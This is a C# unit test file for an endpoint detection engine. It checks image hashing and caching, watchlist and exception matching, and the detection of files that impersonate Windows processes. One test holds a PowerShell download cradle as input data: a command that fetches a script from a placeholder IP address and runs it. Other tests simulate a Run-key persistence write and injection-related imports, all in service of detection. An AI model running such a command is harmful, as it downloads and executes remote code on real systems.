using BruceEDR.Analysis;
using BruceEDR.Configuration;
using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Driver;
using BruceEDR.Hosting;
using BruceEDR.Intel;
using BruceEDR.Security;
using Xunit;

namespace BruceEDR.Tests;

/// <summary>
/// Which file a process runs, as the engine learns it: how often the file is read, what the caches may answer, and what a list
/// entry that names a file by hash, path or signer may rest on.
/// </summary>
public sealed class ImageIdentityTests : IDisposable
{
    private static readonly DateTime T0 = new(2026, 12, 23, 12, 0, 0, DateTimeKind.Utc);
    private static readonly string A = new('a', 64), B = new('b', 64);
    private const string App = @"C:\Users\alex\AppData\Local\Vendor\app.exe";

    private readonly string _dir = Path.Combine(Path.GetTempPath(), "bruce-identity-" + Guid.NewGuid().ToString("N"));
    private readonly ManualClock _clock = new(T0);
    private Watchlist _list = Watchlist.Empty;
    private IocFeed? _feed;
    private int _cachedReads, _freshReads;

    public ImageIdentityTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, recursive: true); } catch { } }

    private DetectionEngine Engine(Func<string, string?> hash, Func<string, string?>? fresh = null, DetectionExceptionList? exceptions = null) =>
        new(new EngineOptions { WarnThreshold = 50, QuarantineThreshold = 80 }, _ => false, new EngineDependencies
        {
            Clock = _clock, Tree = new ProcessTree(_clock), ResolveProcessName = _ => null, Rules = FirstInstallScoreTests.ShippedRules(),
            WatchlistProvider = () => _list, IntelProvider = () => _feed, ExceptionsProvider = () => exceptions,
            ImageHash = path => { _cachedReads++; return hash(path); },
            FreshImageHash = fresh is null ? null : path => { _freshReads++; return fresh(path); },
        });

    private Signal Sig(SignalKind kind, int pid = 4100, string file = "") => new()
    {
        Kind = kind, Pid = pid, ParentPid = kind == SignalKind.ProcessStart ? 3000 : 0, ProcessName = "app.exe",
        ImagePath = kind == SignalKind.ProcessStart ? App : "", FilePath = file, Detail = file, TimestampUtc = _clock.UtcNow,
    };

    private static Watchlist Of(string value, string match, string action)
        => Watchlist.Compile(new[] { new WatchlistEntryConfig { Value = value, Match = match, Action = action } }, e => Assert.Fail(e));

    [Fact]
    public void A_hash_entry_costs_one_look_at_the_file_and_not_one_per_event()
    {
        _list = Of(B, "hash", "quarantine");
        var engine = Engine(_ => A);
        engine.Ingest(Sig(SignalKind.ProcessStart));
        for (int i = 0; i < 1000; i++) engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(1, _cachedReads);

        _list = Of(A, "hash", "quarantine");
        Assert.Contains(engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt")), r => r.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void A_file_that_cannot_be_read_yet_is_tried_again_later()
    {
        _list = Of(A, "hash", "quarantine");
        string? answer = null;
        var engine = Engine(_ => answer);
        engine.Ingest(Sig(SignalKind.ProcessStart));
        for (int i = 0; i < 1000; i++) engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(3, _cachedReads);

        answer = A;
        _clock.Advance(TimeSpan.FromSeconds(31));
        Assert.Contains(engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt")), r => r.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void Asking_for_the_list_after_a_hash_was_added_reads_no_quiet_program()
    {
        var engine = Engine(_ => A);
        for (int pid = 4100; pid < 4200; pid++) engine.Ingest(Sig(SignalKind.ProcessStart, pid));
        _list = Of(A, "hash", "quarantine");
        engine.Snapshot(onlyContained: false);
        Assert.Equal(0, _cachedReads);
        Assert.Contains(engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt")), r => r.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void A_bare_name_is_never_hashed_from_the_current_folder()
    {
        _list = Of(B, "hash", "quarantine");
        var asked = new List<string>();
        var engine = Engine(path => { asked.Add(path); return A; });
        engine.Ingest(Sig(SignalKind.ProcessStart) with { ProcessName = "svchost.exe", ImagePath = "svchost.exe" });
        Assert.Empty(asked);
        const string fake = @"C:\Users\alex\AppData\Local\Temp\svchost.exe";
        engine.Ingest(Sig(SignalKind.ImageLoad, file: fake) with { ProcessName = "svchost.exe" });
        Assert.Equal(new[] { fake }, asked);
    }

    [Fact]
    public void A_hash_added_to_the_feed_reaches_a_program_that_is_already_running()
    {
        static IocFeed Feed(string hash) => IocFeed.Parse(new[] { hash }, "ops");
        _feed = Feed(B);
        var engine = Engine(_ => A);
        engine.Ingest(Sig(SignalKind.ProcessStart));
        engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(0, engine.SnapshotOne(4100)!.Score);

        _feed = Feed(A);
        for (int i = 0; i < 20; i++) engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(60, engine.SnapshotOne(4100)!.Score);
        _feed = Feed(A);
        engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(60, engine.SnapshotOne(4100)!.Score);
        Assert.Equal(1, _cachedReads);
    }

    // ------------------------------------------------------------------------------------ the same size and write time

    [Fact]
    public void Another_file_dressed_as_the_allowed_one_is_not_allowed()
    {
        string file = Path.Combine(_dir, "app.exe");
        var cache = new ImageHashCache();
        File.WriteAllText(file, "the genuine file");
        var written = File.GetLastWriteTimeUtc(file);
        string genuine = cache.Sha256(file)!;
        File.WriteAllText(file, "another file ...");
        File.SetLastWriteTimeUtc(file, written);
        Assert.Equal(genuine, cache.Sha256(file));   // what the cache goes by has not changed

        _list = Of(genuine, "hash", "allow");
        var engine = Engine(cache.Sha256, cache.Sha256Now);
        engine.Ingest(Sig(SignalKind.ProcessStart) with { ImagePath = file });
        for (int i = 0; i < 100; i++) engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(1, _freshReads);
        Assert.DoesNotContain(engine.SnapshotOne(4100)!.ReasonLog, r => r.Text.StartsWith("Allowed by the operator"));
        Assert.NotEqual(genuine, engine.SnapshotOne(4100)!.Sha256);
    }

    [Fact]
    public void An_allowed_file_that_cannot_be_read_is_not_allowed_until_it_can()
    {
        _list = Of(A, "hash", "allow");
        string? now = null;
        var engine = Engine(_ => A, _ => now);
        engine.Ingest(Sig(SignalKind.ProcessStart));
        Assert.DoesNotContain(engine.SnapshotOne(4100)!.ReasonLog, r => r.Text.StartsWith("Allowed by the operator"));
        now = A;
        engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Contains(engine.SnapshotOne(4100)!.ReasonLog, r => r.Text.StartsWith("Allowed by the operator"));
    }

    [Fact]
    public void While_the_allowed_file_cannot_be_read_the_next_entry_counts_once()
    {
        _list = Watchlist.Compile(new[]
        {
            new WatchlistEntryConfig { Value = A, Match = "hash", Action = "allow" },
            new WatchlistEntryConfig { Value = "app.exe", Match = "name", Action = "score", Score = 20 },
        }, e => Assert.Fail(e));
        var engine = Engine(_ => A, _ => null);
        engine.Ingest(Sig(SignalKind.ProcessStart));
        for (int i = 0; i < 10; i++) engine.Ingest(Sig(SignalKind.FileCreate, file: @"C:\Users\alex\note.txt"));
        Assert.Equal(20, engine.SnapshotOne(4100)!.Score);
    }

    [Fact]
    public void An_exception_for_one_build_reads_the_file_itself()
    {
        int Score(string onDisk)
        {
            var exceptions = DetectionExceptionList.Compile(new[]
            { new DetectionExceptionConfig { Rule = "builtin-run-key", Path = App, Sha256 = A } }, _ => false, e => Assert.Fail(e));
            var engine = Engine(_ => A, _ => onDisk, exceptions);
            engine.Ingest(Sig(SignalKind.ProcessStart));
            engine.Ingest(Sig(SignalKind.RegistryWrite) with
            { RegistryKey = @"HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run\x", RegistryValue = "x", Detail = "set-value" });
            return engine.SnapshotOne(4100)!.ReasonLog.Where(r => r.RuleId == "builtin-run-key").Sum(r => r.Points);
        }
        Assert.Equal(0, Score(A));
        Assert.True(Score(B) > 0);
    }

    // ------------------------------------------------------------------------------------------------ the PE cache

    [Fact]
    public void The_analysis_cache_keeps_only_what_is_scored_and_looks_again_at_a_changed_or_locked_file()
    {
        string file = Path.Combine(_dir, "big.exe");
        byte[] listed = new AnalysisPeBuilder(is64: true).AddSection(".text", AnalysisPeBuilder.Fill(0x200, 0x90), 0x60000020)
            .AddImport("kernel32.dll", Enumerable.Range(0, 200).Select(i => "Name" + i).Prepend("CreateRemoteThread").Prepend("WriteProcessMemory").ToArray()).Build();
        File.WriteAllBytes(file, listed);
        var cache = new ImageAnalysisCache();

        using (new FileStream(file, FileMode.Open, FileAccess.Read, FileShare.None)) Assert.Null(cache.Analyze(file));
        var seen = cache.Analyze(file)!;
        Assert.True(seen.IsPeFile);
        Assert.Contains(seen.SuspiciousImports, i => i.Contains("WriteProcessMemory", StringComparison.OrdinalIgnoreCase));
        Assert.Empty(seen.ImportedFunctions);
        Assert.Empty(seen.ImportedDlls);
        Assert.Same(seen, cache.Analyze(file));

        File.WriteAllText(file, "no program any more");
        Assert.False(cache.Analyze(file)!.IsPeFile);
    }

    // ------------------------------------------------------------------------------------------- a drive that came later

    [Fact]
    public void A_drive_that_appears_while_monitoring_gets_its_letter()
    {
        var drives = new List<(string, string)> { (@"\Device\HarddiskVolume3", "C:") };
        long now = 0; int reads = 0;
        var paths = new DevicePaths(() => { reads++; return new DosDeviceMap(drives); }, () => now);
        Assert.Equal(@"\Device\CdRom1\Invoice.exe", paths.ToDos(@"\Device\CdRom1\Invoice.exe"));
        drives.Add((@"\Device\CdRom1", "E:"));
        now = 2001;
        Assert.Equal(@"E:\Invoice.exe", paths.ToDos(@"\Device\CdRom1\Invoice.exe"));
        Assert.Equal(2, reads);

        for (int i = 0; i < 100; i++) paths.ToDos(@"\Device\Mup\server\share\x.exe");
        Assert.Equal(2, reads);
        Assert.Equal(@"C:\a.txt", paths.ToDos(@"C:\a.txt"));
    }

    // ------------------------------------------------------------------------------------------ a false Windows process

    [Fact]
    public void Contain_on_sight_by_path_or_hash_holds_for_a_file_that_only_borrows_a_Windows_name()
    {
        string fake = Path.Combine(_dir, "svchost.exe");
        File.WriteAllText(fake, "x");
        string genuine = Path.Combine(Environment.SystemDirectory, "svchost.exe");

        Assert.Equal(WatchAction.Quarantine, Of(fake, "path", "quarantine").Match("svchost.exe", fake, "", null)!.Action);
        Assert.Equal(WatchAction.Quarantine, Of(A, "hash", "quarantine").Match("svchost.exe", fake, "", A)!.Action);

        // The genuine file, a file nobody can place, and an entry that names no more than the name stay a report.
        Assert.Equal(WatchAction.Warn, Of(genuine, "path", "quarantine").Match("svchost.exe", genuine, "", null)!.Action);
        Assert.Equal(WatchAction.Warn, Of(A, "hash", "quarantine").Match("svchost.exe", genuine, "", A)!.Action);
        Assert.Equal(WatchAction.Warn, Of(A, "hash", "quarantine").Match("svchost.exe", "svchost.exe", "", A)!.Action);
        Assert.Equal(WatchAction.Warn, Of("svchost.exe", "name", "quarantine").Match("svchost.exe", fake, "", null)!.Action);
    }

    // ------------------------------------------------------------------------------------------ the parent of an exception

    [Fact]
    public void A_parent_in_a_folder_a_user_can_write_must_be_named_with_its_signer()
    {
        const string code = @"C:\Users\alex\AppData\Local\Programs\Microsoft VS Code\Code.exe";
        const string ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        static bool AdminOnly(string p) => !p.StartsWith(@"C:\Users", StringComparison.OrdinalIgnoreCase);
        var entry = new DetectionExceptionConfig { Rule = "powershell-download-cradle", Path = ps, Parent = code };
        Assert.Contains("parent's signer", DetectionExceptionList.Problem(entry, AdminOnly));
        entry.CommandLineContains = @"\scripts\build.ps1";
        Assert.Contains("parent's signer", DetectionExceptionList.Problem(entry, AdminOnly));

        entry.CommandLineContains = "";
        entry.ParentSigner = "Microsoft Corporation";
        var list = DetectionExceptionList.Compile(new[] { entry }, AdminOnly, e => Assert.Fail(e));

        int Score(ImageStanding parent)
        {
            var s = new FirstInstallScoreTests.Sim(FirstInstallScoreTests.Neutral) { Exceptions = list };
            s.Start(3000, 900, "Code.exe", code, parent);
            s.Start(4100, 3000, "powershell.exe", ps, FirstInstallScoreTests.SignedAdmin("Microsoft Windows", ps),
                    "powershell.exe -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')");
            return s.Engine.SnapshotOne(4100)!.ReasonLog.Where(r => r.RuleId == "powershell-download-cradle").Sum(r => r.Points);
        }
        Assert.Equal(0, Score(FirstInstallScoreTests.SignedUser("Microsoft Corporation", code)));
        Assert.True(Score(FirstInstallScoreTests.Unsigned(false, code)) > 0);
        Assert.True(Score(FirstInstallScoreTests.SignedUser("Somebody Else", code)) > 0);
    }
}
